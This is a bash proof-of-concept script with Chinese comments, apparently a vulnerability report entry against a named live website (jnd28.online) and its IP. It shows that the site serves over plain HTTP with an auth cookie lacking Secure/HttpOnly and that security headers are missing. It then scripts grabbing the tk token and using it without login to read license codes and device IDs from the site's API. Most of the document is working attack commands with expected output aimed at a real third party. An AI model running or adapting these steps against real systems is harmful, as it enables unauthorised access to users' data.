#!/usr/bin/env bash
# jnd28.online（Zenith 飞投）80 端口明文 HTTP 未跳转 HTTPS + tk cookie 无 Secure/HttpOnly + 全站缺失安全响应头
# 危害链: 明文截获 tk（或前端把同一令牌拼进每个 API URL 的 ?k= 泄露到日志/Referer）
#        → 无需登录读取授权码/设备号/TG 手机号/投注配置（tk 可读全量 /api/*，读面详见同族条目 593）
# 前置: 无需任何凭据；攻击位 = 可观察明文流量的链路（同 Wi-Fi/运营商/中间人）

T="jnd28.online"; IP="119.28.129.22"

echo "== [1] 80 端口明文提供完整站点并明文下发认证令牌（无 301/308 跳转）"
curl -sS --noproxy '*' -H "Host: $T" -D - -o /dev/null "http://$IP/"
# 预判据: HTTP/1.1 200 OK + Content-Length: 353338（完整站点）
#         Set-Cookie: tk=<值>; Path=/; SameSite=Lax   ← 无 Secure、无 HttpOnly
#         无 Location 头 → 未强制 HTTPS
# 失败常见: 返回 301/308 Location: https:// → 已强制跳转，本条不适用；
#          Content-Length 很小 → 被反代改成跳转页，同样不适用。

echo "== [2] 明文可截获的 tk 即可未登录读取敏感业务数据（证明令牌有效性/影响面）"
TK=$(curl -sS --noproxy '*' -H "Host: $T" -D - -o /dev/null "http://$IP/" | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)
curl -sS --noproxy '*' -H "Host: $T" -H "Cookie: tk=$TK" "http://$IP/api/license/state"
# 预判据: 200 {"ok": true, "code": "TGFT-<REDACTED 平台授权码>", "days_left": N, "plan": "...", "device": "DEV-<REDACTED>"}
# ← 授权码/设备号等敏感数据可凭明文截获令牌读取；同族条目 [593] 已证明 tk 可读全量 /api/*
# 失败常见: tk 未取到（CDN/反代剥离 Set-Cookie）→ -D - 看原始响应头，加随机 query 穿缓存

echo "== [3] 全站缺失安全响应头 + 中间件版本泄露（HTTPS 侧同样缺失）"
curl -sS --noproxy '*' -D - -o /dev/null "https://$T/"
# 预判据: 仅有 Cache-Control/Connection/Content-Type/Server: nginx/1.18.0 (Ubuntu)/Vary/Set-Cookie
#         无 Strict-Transport-Security / Content-Security-Policy / X-Frame-Options /
#            X-Content-Type-Options / Referrer-Policy
# 失败常见: 出现 HSTS → 已加固，本条不适用；Server 头可能被反代改写/清除

echo "== 补充事实（扩大泄露面）"
echo "  - 前端把同一令牌作为 ?k= 拼进每个 API URL → 令牌还会进访问日志/Referer/浏览器历史"
echo "  - TLS 侧可用 openssl s_client -connect $T:443 复核证书与协议（本轮已复核）"